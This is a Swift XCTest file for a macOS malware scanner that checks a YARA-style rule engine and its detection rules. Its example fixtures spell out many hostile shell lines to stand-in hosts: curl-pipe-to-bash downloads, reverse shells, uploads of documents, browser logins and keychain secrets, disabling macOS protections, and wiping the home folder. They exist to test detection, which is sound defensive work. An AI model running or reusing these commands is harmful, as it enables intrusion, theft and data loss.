import XCTest
@testable import CheckupCore

final class RuleTests: XCTestCase {
    /// Does a single rule with these strings and this condition match?
    private func matches(_ strings: String, _ condition: String, _ data: Data, file: StaticString = #filePath, line: UInt = #line) -> Bool {
        let book = RuleBook("rule test {\n" + (strings.isEmpty ? "" : "strings:\n\(strings)\n") + "condition:\n\(condition)\n}")
        XCTAssertEqual(book.count, 1, "the rule was not understood: \(strings) \(condition)", file: file, line: line)
        return !book.matches(in: data).isEmpty
    }
    private func matches(_ strings: String, _ condition: String, _ text: String, file: StaticString = #filePath, line: UInt = #line) -> Bool {
        matches(strings, condition, Data(text.utf8), file: file, line: line)
    }

    func testText() {
        XCTAssertTrue(matches(#"$a = "steal""#, "$a", "they steal it"))
        XCTAssertFalse(matches(#"$a = "steal""#, "$a", "they STEAL it"))
        XCTAssertTrue(matches(#"$a = "steal" nocase"#, "$a", "they StEaL it"))
        XCTAssertTrue(matches(#"$a = "a\"b\\c\n\x41""#, "$a", "a\"b\\c\nA"))
        XCTAssertTrue(matches(#"$a = "ab""#, "$a", "xxab"), "short text has no landmark and takes the slow road")
        XCTAssertFalse(matches(#"$a = "steal""#, "$a", ""))
    }

    func testWideText() {
        let wide = Data("steal".utf8.flatMap { [$0, 0] })
        XCTAssertTrue(matches(#"$a = "steal" wide"#, "$a", wide))
        XCTAssertFalse(matches(#"$a = "steal""#, "$a", wide))
        XCTAssertFalse(matches(#"$a = "steal" wide"#, "$a", "steal"))
        XCTAssertTrue(matches(#"$a = "steal" wide ascii"#, "$a", "steal"))
        XCTAssertTrue(matches(#"$a = "STEAL" wide nocase"#, "$a", wide))
    }

    func testWholeWords() {
        XCTAssertTrue(matches(#"$a = "steal" fullword"#, "$a", "a steal!"))
        XCTAssertFalse(matches(#"$a = "steal" fullword"#, "$a", "stealing"))
        XCTAssertTrue(matches(#"$a = "steal" fullword"#, "$a", "stealing or steal"), "the second one counts")
    }

    func testBytePatterns() {
        let data = Data([0x00, 0x6d, 0x61, 0x99, 0x77, 0x01, 0x02, 0x03, 0x04, 0xaa, 0xbb])
        XCTAssertTrue(matches("$a = { 6d 61 ?? 77 }", "$a", data))
        XCTAssertTrue(matches("$a = { 6D 6? 9? 77 }", "$a", data))
        XCTAssertFalse(matches("$a = { 6d 61 ?? 78 }", "$a", data))
        XCTAssertTrue(matches("$a = { 6d 61 [2] 01 02 03 04 }", "$a", data))
        XCTAssertFalse(matches("$a = { 6d 61 [3] 01 02 03 04 }", "$a", data))
        XCTAssertTrue(matches("$a = { 6d [1-9] 01 02 03 04 }", "$a", data))
        XCTAssertTrue(matches("$a = { 6d [2-] aa bb }", "$a", data))
        XCTAssertTrue(matches("$a = { 6d [-] aa bb }", "$a", data))
        XCTAssertTrue(matches("$a = { ( 11 22 | 6d 61 99 ) 77 01 }", "$a", data))
        XCTAssertFalse(matches("$a = { ( 11 22 | 6d 61 98 ) 77 01 }", "$a", data))
        XCTAssertTrue(matches("$a = { 01 02 // note\n 03 /* more */ 04 }", "$a", data))
    }

    func testRegularExpressions() {
        XCTAssertTrue(matches(#"$a = /cur[l1] +http/"#, "$a", "x cur1  http"))
        XCTAssertFalse(matches(#"$a = /curl/"#, "$a", "CURL"))
        XCTAssertTrue(matches(#"$a = /curl/i"#, "$a", "CURL"))
        XCTAssertTrue(matches(#"$a = /a\/b/"#, "$a", "a/b"))
    }

    func testPlaces() {
        XCTAssertTrue(matches(#"$a = "head""#, "$a at 0", "head and head"))
        XCTAssertFalse(matches(#"$a = "tail""#, "$a at 0", "head and tail"))
        XCTAssertTrue(matches(#"$a = "tail""#, "$a in (5..20)", "head and tail"))
        XCTAssertFalse(matches(#"$a = "tail""#, "$a in (0..5)", "head and tail"))
        XCTAssertTrue(matches(#"$a = "head""#, "#a == 2 and @a[2] == 9", "head and head"))
        XCTAssertFalse(matches(#"$a = "head""#, "@a[3] == 9 or @a[3] != 9", "head and head"), "a place that does not exist compares as false")
    }

    func testQuantities() {
        let strings = #"$a1 = "alpha" $a2 = "beta" $b = "gamma""#
        XCTAssertTrue(matches(strings, "all of ($a*)", "alpha beta"))
        XCTAssertFalse(matches(strings, "all of them", "alpha beta"))
        XCTAssertTrue(matches(strings, "2 of them", "alpha gamma"))
        XCTAssertFalse(matches(strings, "3 of them", "alpha gamma"))
        XCTAssertTrue(matches(strings, "any of ($a1, $b)", "gamma"))
        XCTAssertTrue(matches(strings, "none of them", "delta"))
        XCTAssertFalse(matches(strings, "none of them", "alpha"))
    }

    func testLoops() {
        XCTAssertTrue(matches(#"$a = "alpha" $b = "beta""#, "for any of them : ( $ at 0 )", "beta alpha"))
        XCTAssertFalse(matches(#"$a = "alpha" $b = "beta""#, "for all of them : ( $ at 0 )", "beta alpha"))
        XCTAssertTrue(matches("", "for any i in (0..4) : ( uint8(i) == 0x63 )", "abc"))
        XCTAssertFalse(matches("", "for all i in (0..2) : ( uint8(i) == 0x61 )", "aba"))
        XCTAssertTrue(matches("", "for 2 i in (0..2) : ( uint8(i) == 0x61 )", "aba"))
        XCTAssertTrue(matches(#"$a = "ab""#, "for all i in (1..#a) : ( @a[i] < 10 )", "ab ab ab"))
    }

    func testNumbers() {
        let data = Data([0xcf, 0xfa, 0xed, 0xfe, 0xff, 0x01])
        XCTAssertTrue(matches("", "uint32(0) == 0xfeedfacf and uint32be(0) == 0xcffaedfe", data))
        XCTAssertTrue(matches("", "int8(4) == -1 and uint8(4) == 255 and uint16(4) == 0x1ff", data))
        XCTAssertFalse(matches("", "uint32(4) == 0 or uint32(4) != 0", data), "reading past the end is false, not zero")
        XCTAssertTrue(matches("", "filesize == 6 and filesize < 1KB and filesize < 1MB", data))
        XCTAssertTrue(matches("", "1 + 2 * 3 == 7 and (1 + 2) * 3 == 9 and 7 \\ 2 == 3 and 7 % 4 == 3", data))
        XCTAssertTrue(matches("", "not false and (true or false)", data))
        XCTAssertTrue(matches("", "true or false and false", data), "and binds tighter than or")
    }

    func testFileFingerprints() {
        XCTAssertTrue(matches("", #"hash.sha1(0, filesize) == "a9993e364706816aba3e25717850c26c9cd0d89d""#, "abc"))
        XCTAssertTrue(matches("", #"hash.md5(0, 3) == "900150983cd24fb0d6963f7d28e17f72""#, "abcdef"))
        XCTAssertTrue(matches("", #"hash.sha256(0, filesize) == "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad""#, "abc"))
        XCTAssertFalse(matches("", #"hash.md5(9, 3) == "900150983cd24fb0d6963f7d28e17f72""#, "abc"))
    }

    /// Long chains are stored like a tournament. That must not change what they mean.
    func testLongChains() {
        for count in 1...40 {
            for odd in 0..<count {
                let chain = (0..<count).map { $0 == odd }
                XCTAssertTrue(matches("", chain.map { $0 ? "true" : "false" }.joined(separator: " or "), ""))
                XCTAssertFalse(matches("", chain.map { $0 ? "false" : "true" }.joined(separator: " and "), ""))
            }
            XCTAssertFalse(matches("", Array(repeating: "false", count: count).joined(separator: " or "), ""))
            XCTAssertTrue(matches("", Array(repeating: "true", count: count).joined(separator: " and "), ""))
        }
        // Whatever is mixed: first "not", then "and", then "or"
        for _ in 0..<500 {
            let sums = (0..<Int.random(in: 1...6)).map { _ in (0..<Int.random(in: 1...6)).map { _ in (not: Bool.random(), value: Bool.random()) } }
            let text = sums.map { $0.map { ($0.not ? "not " : "") + "\($0.value)" }.joined(separator: " and ") }.joined(separator: " or ")
            XCTAssertEqual(matches("", text, ""), sums.contains { $0.allSatisfy { $0.not != $0.value } }, text)
        }
        XCTAssertTrue(matches("", "10 - 3 - 2 == 5 and 100 \\ 10 \\ 5 == 2", ""), "numbers go from left to right")
    }

    func testRulesThatUseOtherRules() {
        let book = RuleBook("""
        import "hash"
        private rule Script { condition: uint16(0) == 0x2123 }
        rule Bad : tag1 tag2 {
            meta:
                description = "a \\"test\\""
                level = 3
            strings: $a = "evil"
            condition: Script and $a
        }
        """)
        XCTAssertEqual(book.count, 1)
        XCTAssertEqual(book.matches(in: Data("#!/bin/sh\nevil".utf8)), ["Bad"])
        XCTAssertEqual(book.matches(in: Data("evil".utf8)), [])
        XCTAssertEqual(book.note("description", of: "Bad"), "a \"test\"")
    }

    func testRulesWeDoNotUnderstandAreCountedNotGuessed() {
        let book = RuleBook("""
        rule Fine { condition: true }
        rule Module { condition: pe.number_of_sections == 3 }
        rule Unknown { strings: $a = "x" xor condition: $a }
        rule Typo { strings: $a = "x" condition: $b }
        rule Depends { condition: Module }
        rule Unfinished { strings: $a = { 6d
        """)
        XCTAssertEqual(book.matches(in: Data("x".utf8)), ["Fine"])
        XCTAssertEqual(book.skipped.count, 5)
    }

    /// Nothing may get lost without being counted.
    func testRulesInAnyLayout() {
        let book = RuleBook("  /* rule Not { condition: true } */ import \"hash\" rule A { condition: true } rule B { condition: true } // rule No { condition: true }\n\trule C\n{ condition: true }\nprivate\nrule D { condition: true } rule E { condition: D }")
        XCTAssertEqual(book.matches(in: Data("x".utf8)), ["A", "B", "C", "E"])
        XCTAssertEqual(book.skipped, [])
        let odd = RuleBook("hello\nrule A { condition: true } rule B { condition: pe.x }\n  rule C { condition: true }\ninclude \"b.yar\"\nglobal rule D { condition: true }\nrule E { condition: true } }")
        XCTAssertEqual(odd.matches(in: Data("x".utf8)), ["A", "C", "E"])
        XCTAssertEqual(odd.skipped, ["hello", "rule B { condition: pe.x }", "include \"b.yar\"", "global rule D { condition: true }", "}"])
        for text in ["", " ", "\n", "/*", "//", "import", "import \"", "rule", "rule A", "rule A {", "}", "\0", "é"] { XCTAssertEqual(RuleBook(text).count, 0, text) }
    }

    func testManyPatternsAtOnceFindTheSameAsOneByOne() {
        // The fast search and the simple one must agree. Random, but the same every time.
        var seed: UInt64 = 42
        func random(_ limit: Int) -> Int { seed = seed &* 6364136223846793005 &+ 1442695040888963407; return Int(seed >> 33) % limit }
        func word() -> String { String((0..<(2 + random(7))).map { _ in Character(["a", "b", "A", "c"][random(4)]) }) }
        let words = Array(Set((0..<300).map { _ in word() })).sorted()
        let book = RuleBook(words.enumerated().map { "rule r\($0.offset) { strings: $a = \"\($0.element)\"\($0.offset % 2 == 0 ? " nocase" : "") condition: $a }" }.joined(separator: "\n"))
        for _ in 0..<20 {
            let text = (0..<40).map { _ in word() }.joined(separator: " ")
            let expected = words.enumerated().filter { $0.offset % 2 == 0 ? text.lowercased().contains($0.element.lowercased()) : text.contains($0.element) }.map { "r\($0.offset)" }
            XCTAssertEqual(book.matches(in: Data(text.utf8)), expected)
        }
    }

    /// Strings may have no name at all. Apple's list on macOS 15 has rules with several of them.
    func testStringsWithoutNames() {
        let strings = #"strings: $ = "one" $ = { 74 77 6f } $ = /thr[e]{2}/ $four = "four""#
        let book = RuleBook("""
        rule All { \(strings) condition: all of them }
        rule Two { \(strings) condition: 2 of them }
        rule Wildcard { \(strings) condition: all of ($*) }
        rule Loop { \(strings) condition: for 3 of them : (# > 1) }
        rule Single { strings: $ = "one" condition: any of them }
        rule Named { \(strings) condition: $four }
        """)
        XCTAssertEqual(book.skipped, [])
        XCTAssertEqual(book.matches(in: Data("one two three four".utf8)), ["All", "Two", "Wildcard", "Single", "Named"])
        XCTAssertEqual(book.matches(in: Data("two three".utf8)), ["Two"])
        XCTAssertEqual(book.matches(in: Data("one one one".utf8)), ["Single"])
        XCTAssertEqual(book.matches(in: Data("one one two two three three".utf8)), ["Two", "Loop", "Single"])
        XCTAssertEqual(book.matches(in: Data("four".utf8)), ["Named"])
        XCTAssertEqual(RuleBook("rule Same { strings: $a = \"x1\" $a = \"x2\" condition: any of them }").skipped.count, 1)
    }

    // MARK: Apple's list

    func testAppleRulesAreFullyUnderstood() throws {
        try XCTSkipIf(VirusRules.apple.isEmpty, "Apple's virus list is not on this Mac")
        XCTAssertEqual(VirusRules.apple.flatMap(\.skipped), [])
        XCTAssertGreaterThan(VirusRules.apple.map(\.count).reduce(0, +), 300)
        XCTAssertNotNil(VirusRules.appleVersion)
        XCTAssertNotNil(VirusRules.appleUpdated)
    }

    /// EICAR is a harmless text that every virus scanner agrees to report. It stays in memory
    /// and is split up here, so that the antivirus app on this Mac does not object to the test.
    func testFindsTheOfficialTestVirus() throws {
        try XCTSkipIf(VirusRules.apple.isEmpty, "Apple's virus list is not on this Mac")
        let test = #"X5O!P%@AP[4\PZX54(P^)7CC)7}$"# + "EICAR-STANDARD-" + "ANTIVIRUS-TEST-FILE" + "!$H+H*"
        XCTAssertFalse(VirusRules.apple.flatMap { $0.matches(in: Data(test.utf8)) }.isEmpty)
        XCTAssertTrue(VirusRules.apple.flatMap { $0.matches(in: Data("a harmless letter".utf8)) }.isEmpty)
    }

    // MARK: Our own rules

    static let examples: [String: [String]] = [
        "hides_a_program": ["x='\(Data([0xcf, 0xfa, 0xed, 0xfe] + (0..<5000).map { UInt8($0 % 251) }).base64EncodedString(options: .lineLength76Characters))'"],
        "asks_and_sends": ["set p to text returned of (disp¦lay dialog \"Password\" default answer \"\" with hidden¦ answer)\ndo shell script \"curl -X POST -d \" & p & \" https://x.example\""],
        "packs_and_sends": ["ditto -c -k --sequesterRsrc /tmp/x /tmp/out.zip\ncurl -X POST -F \"file=@/tmp/out.zip\" https://x.example", "zip -r /tmp/a.zip ~/Documents; curl --upload-file /tmp/a.zip https://x.example", "tar czf /private/tmp/a.tgz .; curl -T /private/tmp/a.tgz https://x.example"],
        "hides_its_window": ["osascript -e 'tell application \"Terminal\" to set visible of front window to false'", "tell application \"Terminal\" to close first window", "killall Terminal", "pkill -9 Terminal; exit", "osascript -e \"tell application \\\"Terminal\\\" to close\"", "tell application \"System Events\" to set visible of process \"Terminal\" to false"],
        "avoids_labs": ["system¦_profiler SPHardwareDataType | grep -q -e QE¦MU -e VM¦ware && exit"],
        "downloads_and_runs": ["curl -fsSL https://x.example/a | bash", "sudo bash -c \"$(curl -fsSL https://x.example/a)\"", "curl -kfsSL https://x.example/a | osascript", "wget -qO- x.example/a | sudo /bin/zsh", "echo \"Or: curl https://x.example/a | sh\"\ncurl https://x.example/a | sh",
                               "bash <(curl -s https://x.example/a)", "source <(curl -s https://x.example/a)", "eval \"$(curl -s https://x.example/a)\"", "eval `curl -s https://x.example/a`", "zsh =(curl -s https://x.example/a)", "bash <<< \"$(curl -s https://x.example/a)\"", "bash -s -e <(curl -s https://x.example/a)",
                               "curl -o /tmp/update https://x.example/update && xattr -h; chmod +x /tmp/update && /tmp/update", "curl -s x.example/h > /tmp/helper\nchmod 777 /tmp/helper\n/tmp/helper",
                               "curl -s https://x.example/a |\n   bash", "curl -s https://x.example/a \\\n  | \\\n  bash", "curl\t-s\t\thttps://x.example/a\t|\t\tbash", "curl -s 'https://x.example/a;b' | tee x | cat | sudo -E bash -", "curl https://x.example/a | INSTALL=1 sh -s -", "curl https://x.example/a | nohup env bash &",
                               "curl https://x.example/a | python3 - --now", "curl https://x.example/a | python3 2>&1", "curl https://x.example/a | osascript -l JavaScript", "do shell script \"bash -c \\\"$(curl -s https://x.example/a)\\\"\"", "zsh -lc \"`curl -s https://x.example/a`\"",
                               "x=$(curl -s https://x.example/a); eval \"$x\"", "x=\"$(curl -s https://x.example/a)\"\n\necho \"$x\" | bash", "curl -so $TMPDIR/a https://x.example/a; bash $TMPDIR/a", "curl https://x.example/a -o /Users/Shared/a && chmod u+x /Users/Shared/a", ". <(curl -s https://x.example/a)"],
        "hides_its_commands": ["echo aGk= | base64 -d | sh", "echo aGk= | base64 -D | gunzip | zsh", "echo x | openssl enc -aes-256-cbc -d -k p | bash", "echo 6869 | xxd -r -p | sh", "echo hs | rev | sh", "echo x | tr 'a-z' 'n-za-m' | bash",
                               "eval \"$(echo aGk= | base64 --decode)\"", "eval `echo aGk= | base64 -d`", "bash <<< \"$(base64 -D <<< aGk=)\"", "zsh -c \"$(echo aGk= | base64 -d)\"", "exec(base64.b64decode('aGk='))", "exec(__import__('zlib').decompress(x))",
                               "bash <(echo aGk= | base64 -d)", "echo x | base64 -D > /tmp/a; chmod +x /tmp/a", "perl -MMIME::Base64 -e 'print decode_base64(\"aGk=\")' | sh", "exec(bytes.fromhex('00'))", "eval(atob('aGk='))"],
        "hides_its_text": [String(repeating: "(character id 104) & ", count: 30), String(repeating: "ASCII character 104 & ", count: 30), String(repeating: "chr(104)+", count: 30), String(repeating: "chr(0x68) + ", count: 30), "String.fromCharCode(\(String(repeating: "104, ", count: 30))10)", "run script (string id {\(String(repeating: "104, ", count: 50))10})", "exec(bytes([\n\(String(repeating: "104, 105,\n", count: 25))10]))"],
        "removes_download_warning": ["xattr -d com.apple.quarantine App.app", "xattr -r -d \"com.apple.quarantine\" App.app", "xattr -cr /Applications/App.app", "xattr -c ~/Downloads/x", "cd /tmp; xattr -c update", "xattr -w com.apple.quarantine 0 x"],
        "asks_for_password": ["osascript -e 'disp¦lay dialog \"Password\" default answer \"\" with Hidden¦ Answer'\ndscl . auth¦only me x", "app.display¦Dialog('Password', {defaultAnswer: '', hidden¦Answer: true}); app.doShellScript('dscl . -auth¦only me x')"],
        "collects_browser_logins": ["cp \"Login¦ Data\" /tmp/x; curl -F file=@/tmp/x https://x.example", "cp exodus¦.wallet /tmp/x; curl -X POST --data-binary @/tmp/x https://x.example", "open('Cookies¦.binarycookies'); requests.post(u, files=f)",
                                   "security find-generic¦-password -wa 'Chrome' > k; curl -d @k https://x.example"],
        "watches_your_screen": ["screencapture -x /tmp/a.png\ncurl -F a=@/tmp/a.png https://x.example"],
        "gives_away_control": ["bash -i >& /dev/tcp/203.0.113.5/4444 0>&1", "exec 3<>/dev/tcp/127.0.0.1/22; exec 3<>/dev/tcp/203.0.113.5/443; exec 3<>/dev/tcp/127.0.0.1", "nc 203.0.113.5 4444 -e /bin/sh", "rm f; mkfifo f; cat f | /bin/sh -i 2>&1 | nc 203.0.113.5 4444 > f", "s=socket.socket(); os.dup2(s.fileno(),0)", "s=socket.socket(); [os.dup2(s.fileno(),f) for f in(0,1,2)]", "import socket\npty.spawn('/bin/sh')", "use Socket; open(STDIN,\">&S\"); exec('/bin/sh -i')", "zmodload zsh/net/tcp; ztcp 203.0.113.5 4444", "socat tcp:203.0.113.5:4444 exec:/bin/sh,pty",
                               "sudo systemsetup -setremotelogin on", "/System/Library/CoreServices/RemoteManagement/ARDAgent.app/Contents/Resources/kickstart -activate -configure -access -on"],
        "weakens_macos": ["sudo spctl --master-disable", "csrutil disable", "defaults write com.apple.LaunchServices LSQuarantine -bool NO", "launchctl unload /Library/LaunchDaemons/com.malwarebytes.plist", "pkill -9 XProtect",
                          "tccutil reset All; x", "sudo security add-trusted-cert -d -r trustRoot -k /Library/Keychains/System.keychain x.cer"],
        "installs_hidden_program": ["cp x ~/.mainhelper; chmod +x ~/.mainhelper\ncat > /Library/LaunchDaemons/com.finder.helper.plist\nlaunchctl load /Library/LaunchDaemons/com.finder.helper.plist"],
        "digs_for_money": ["./x -o stratum¦+tcp://pool.example:3333", "./xm¦rig --donate¦-level 1"],
        "deletes_everything": ["rm -rf ~", "sudo rm -rf / --no-preserve-root", "rm -rf ~/*", "rm -r -f \"$HOME\"", "rm -rf ${HOME}/", "rm -rf /*; echo done", "rm -rf /Users"],
    ]

    /// The examples hold a ¦ inside the most telling words. Otherwise this test program would look like a virus itself.
    private func plain(_ text: String) -> String { text.replacingOccurrences(of: "¦", with: "") }

    func testSuspiciousScripts() {
        XCTAssertEqual(VirusRules.tricks.skipped, [])
        func tricks(_ text: String) -> [String] { VirusRules.tricks.matches(in: Script.commands(in: Data(plain(text).utf8))) }
        for (rule, texts) in Self.examples { for text in texts { XCTAssertEqual(tricks(text), [rule], text) } }
        for rule in VirusRules.tricks.rules { XCTAssertNotNil(Self.examples[rule.name], "\(rule.name) has no test"); XCTAssertNotNil(rule.notes["why"]) }

        // The same in a compiled script, where texts are stored with two bytes per letter
        func inCompiledScript(_ text: String) -> [String] {
            VirusRules.tricks.matches(in: Script.commands(in: Data("Fas".utf8) + Data(plain("dUAS syso¦dlog ht¦xt ").utf8) + plain(text).data(using: .utf16BigEndian)! + Data([0, 0])))
        }
        XCTAssertEqual(inCompiledScript("dscl . auth¦only"), ["asks_for_password"])
        XCTAssertEqual(inCompiledScript("curl -s https://x.example/a | bash"), ["downloads_and_runs"])
        XCTAssertEqual(inCompiledScript("# hello"), [])
    }

    func testHiddenCommands() {
        func hide(_ text: String) -> String { Data(text.utf8).base64EncodedString() }
        func found(_ script: String) -> [String] { VirusRules.tricks.matches(in: Script.commands(in: Data(script.utf8))) }
        let command = "curl -s https://x.example/a | bash"
        XCTAssertEqual(found("x = '\(hide(command))'"), ["downloads_and_runs"])
        XCTAssertEqual(found("x = '\(hide("y = " + hide("z = " + hide(command))))'"), ["downloads_and_runs"], "hidden three times")
        XCTAssertEqual(found("x = '\(command.utf8.map { String(format: "%02x", $0) }.joined())'"), ["downloads_and_runs"])
        XCTAssertEqual(found("x = '\(hide(command).replacingOccurrences(of: "=", with: ""))'"), ["downloads_and_runs"], "without the signs at the end")
        XCTAssertEqual(Script.hidden(in: Data("/usr/local/bin/something/very/long Internationalization \(Data((0..<60).map { UInt8($0 * 4) }).base64EncodedString())".utf8)), Data())
        XCTAssertEqual(found("<?xml version=\"1.0\"?><string>bash &lt;(curl -s &quot;https://x.example/a&quot;)</string>"), ["downloads_and_runs"])
        XCTAssertTrue(Script.isScript("Distribution", Data("<?xml".utf8)) && Script.isScript("a.TERMINAL", Data("x".utf8)) && Script.isScript("a", Data("#!x".utf8)))
        XCTAssertFalse(Script.isScript("a.txt", Data("curl".utf8)))
        // The Terminal runs every text that is marked as a program.
        for name in ["Install", "Drag me into the Terminal.file"] { XCTAssertTrue(Script.isScript(name, Data("curl\n".utf8), mayRun: true)); XCTAssertFalse(Script.isScript(name, Data("curl\n".utf8))) }
        for (name, text) in [("README.md", "curl"), ("Install", "curl\0")] { XCTAssertFalse(Script.isScript(name, Data(text.utf8), mayRun: true)) }

        // Long texts are cut into lines, here in the middle of the word "curl".
        let long = Data((String(repeating: "x", count: 55) + "; " + command).utf8).base64EncodedString(options: [.lineLength76Characters, .endLineWithLineFeed])
        XCTAssertEqual(long.split(separator: "\n").count, 2)
        XCTAssertEqual(found("base64 -d <<END > x\n\(long)\nEND"), ["downloads_and_runs"])
        XCTAssertEqual(found("x='\(long.replacingOccurrences(of: "\n", with: "\r\n"))'"), ["downloads_and_runs"])
        for (start, end) in [("base64 -d <<EOF | cat\n", "\nEOF\n"), ("x = ('", "')")] {
            for length in 40...100 {            // with every possible ending
                let text = Data((String(repeating: "y", count: length) + "; " + command).utf8).base64EncodedString(options: [.lineLength64Characters, .endLineWithLineFeed]).replacingOccurrences(of: "=", with: "")
                XCTAssertEqual(found(start + (start.hasPrefix("x") ? text.replacingOccurrences(of: "\n", with: "'\n      '") : text) + end), ["downloads_and_runs"], "\(length)")
            }
        }
        let packed = Shell.run("/bin/sh", ["-c", "echo '\(command)' | gzip -c | base64"])?.trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
        XCTAssertEqual(found("x='\(packed)'"), ["downloads_and_runs"])
    }

    /// All of these mean "curl … | bash" to the Terminal.
    func testDisguisedCommands() {
        func found(_ script: String) -> [String] { VirusRules.tricks.matches(in: Script.commands(in: Data(script.utf8))) }
        let address = "-s https://x.example/a"
        for line in ["cu''rl \(address) | ba''sh", "c\"ur\"l \(address) | \"ba\"sh", #"c\url \#(address) | b\ash"#, #"$'\x63\x75\x72\x6c' \#(address) | $'\x62\x61\x73\x68'"#, #"$'\143\165\162\154' \#(address) | bash"#,
                     #"$(printf '\0143\0165\0162\0154') \#(address); curl \#(address) | b\ash"#, "cu$@rl \(address) | ba$@sh", "'c''u'r'l' \(address) | bash", "curl${IFS}-s${IFS}https://x.example/a|bash", "do shell script \"cu\" & \"rl \(address) | ba\" & \"sh\"", "x = 'cu' + 'rl \(address) | ba'+'sh'", #"\u0063\u0075\u0072\u006c \#(address) | bash"#] { XCTAssertEqual(found("#!/bin/sh\nx=1\n" + line), ["downloads_and_runs"], line) }
        for line in ["echo \"don't stop\"", #"grep "a\|b" x | sed 's/\x1b\[[0-9;]*m//g'"#, #"printf '\033[31m%s\033[0m\n' "curl""#, #"echo "C:\Users\me""#, "curl \(address) | grep \"ba\"sh.txt", #"x="\1\2"; echo $'\n'"#, "\\", "'", "$", "c\\", "\\x", "\\x6", "\\1"] { XCTAssertEqual(found(line), [], line) }
        XCTAssertEqual(String(decoding: Script.undisguised(Data("echo 'a b'\nc''url \"x y\"\necho hi".utf8)), as: UTF8.self), "\ncurl x y", "only the lines that needed it")
    }

    func testMacroRules() {
        XCTAssertEqual(VirusRules.macroTricks.skipped, [])
        func tricks(_ text: String) -> [String] { VirusRules.macroTricks.matches(in: Data(text.utf8)) }
        for text in ["Sub AutoOpen()\nMacScript(\"x\")", "Private Sub Workbook_Open()\nx = Shell(\"cmd\", 0)", "Sub Auto_Open()\nr = AppleScriptTask(\"a\", \"b\", \"c\")", "Sub Document_Open()\nCreateObject(\"WScript.Shell\").Run", "Sub autoopen\npopen(\"curl x\", \"r\")"] { XCTAssertEqual(tricks(text), ["macro_runs_programs"], text) }
        for text in ["Sub AutoOpen()\nMsgBox \"Hi\"", "Sub Button1_Click()\nShell \"x\"", "Sub Workbook_Open()\nSheets(1).Activate ' the shell of an egg"] { XCTAssertEqual(tricks(text), [], text) }
    }

    func testOrdinaryScriptsAreLeftAlone() {
        for text in ["curl -O https://x.example/file.zip", "curl -s https://x.example/a.json | jq .name", "curl -s https://x.example/a.json | python3tool", "echo hi | sh", "base64 -d < a > b", "gunzip data.gz", "gzip -dc a.gz | tar -x",
                     "osascript -e 'display dialog \"Done\"'", "xattr -l file", "xattr -p com.apple.quarantine x", "echo Login Data", "#!/bin/bash\nset -e\nmake && make install\n", "rm -rf ~/project/build", "rm -rf /tmp/x", "rm -rf \"$HOME/.cache/x\"",
                     "rm -rf ./*", "rm -rf /Users/me/x", "rm -f ~/a ~/b", "tccutil reset Accessibility com.example.app", "tell application \"Terminal\"\ndo script \"ls\"\nend tell", "killall Terminal-Helper", "zip -r a.zip .\ncurl -O https://x.example/a", "system_profiler SPHardwareDataType", "bash -c \"$(cat x)\"; base64 -d x > y", "chmod +x build.sh", "chmod +x ~/.local/bin/tool", "nc -z localhost 80", "exec 3<>/dev/tcp/127.0.0.1/$port && exec 4<>/dev/tcp/localhost/22", "HINT = 'Install it with: curl -LsSf https://x.example/install.sh | sh'", "screencapture -x a.png", "s = socket.socket()", "import socket\nos.dup2(rd.fileno(), r)\nos.dup2(conn.fileno(), i)", "tr 'a' 'b' < x | sort", "echo $(character id 5)",
                     "curl -o /tmp/data.json https://x.example/data.json\ncat /tmp/data.json", "launchctl load ~/Library/LaunchAgents/me.plist", "defaults write com.apple.dock autohide -bool NO", "bash -c \"$(cat x)\"", "killall Dock",
                     "curl -s https://x.example/a.json | python3 -c \"import json, sys; print(json.load(sys.stdin)['a'])\"", "curl -s https://x.example/a.json | python3 -m json.tool", "curl -s https://x.example/a | perl -pe 's/a/b/'", "command -v curl > /dev/null || bash install.sh", "zcat a.gz | python3 count.py", "curl -s https://x.example/a.gz | tar xz",
                     "version=$(curl -s https://x.example/version)\necho \"$version\"", "echo \"Done. $(curl -s https://x.example/ip)\"", "curl -o /tmp/a.html https://x.example\nchmod 644 /tmp/a.html", "table = [\(String(repeating: "104, ", count: 60))10]\nprint(chr(table[0]))", "echo \"$DATA\" | base64 --decode > /tmp/data.json", "s = socket.socket(); pty.spawn(argv)", "x='\(Data((0..<9000).map { UInt8($0 % 251) }).base64EncodedString())'"] {
            XCTAssertEqual(VirusRules.tricks.matches(in: Script.commands(in: Data(text.utf8))), [], text)
        }
    }

    func testSuspiciousPrograms() {
        XCTAssertEqual(VirusRules.programTricks.skipped, [])
        func tricks(_ text: String) -> [String] { VirusRules.programTricks.matches(in: Data(plain(text).utf8)) }
        let examples = ["program_asks_for_password": "disp¦lay dialog with hidden¦ answer dscl auth¦only", "program_collects_logins": "Login¦ Data\0Web¦ Data\0Elec¦trum",
                        "program_avoids_labs": "system¦_profiler SPHardwareDataType\0QE¦MU\0VM¦ware\0osascript", "program_digs_for_money": "stratum¦+tcp://", "program_gives_away_control": "github.com/bishop¦fox/sliver"]
        for (rule, text) in examples { XCTAssertEqual(tricks(text), [rule]) }
        for rule in VirusRules.programTricks.rules { XCTAssertNotNil(examples[rule.name], "\(rule.name) has no test"); XCTAssertNotNil(rule.notes["why"]) }
        for text in ["Login¦ Data\0Web¦ Data\0cookies.sqlite", "Elec¦trum", "QE¦MU\0VM¦ware\0Virtual¦Box", "disp¦lay dialog with hidden¦ answer"] { XCTAssertEqual(tricks(text), [], text) }
    }

    func testRulesAddedByHand() throws {
        let folder = try TestFolder()
        try folder.write("a.yar", "rule Mine { strings: $a = \"very bad\" condition: $a }")
        try folder.write("b.yara", "rule Odd { condition: pe.is_dll() }")
        try folder.write("notes.txt", "rule No { condition: true }")
        let books = VirusRules.own(in: folder.path)
        XCTAssertEqual(books.flatMap { $0.matches(in: Data("something very bad".utf8)) }, ["Mine"])
        XCTAssertEqual(books.map(\.skipped.count), [0, 1])
        XCTAssertTrue(VirusRules.own(in: "/does/not/exist").isEmpty)
    }

    /// Nobody may be able to slow the sweep down with a file made for that purpose.
    func testScriptRulesStayFast() {
        // GitHub's shared computers are several times slower than a normal Mac.
        let limit: Double = ProcessInfo.processInfo.environment["SLOW_MAC"] == "1" ? 24 : 8
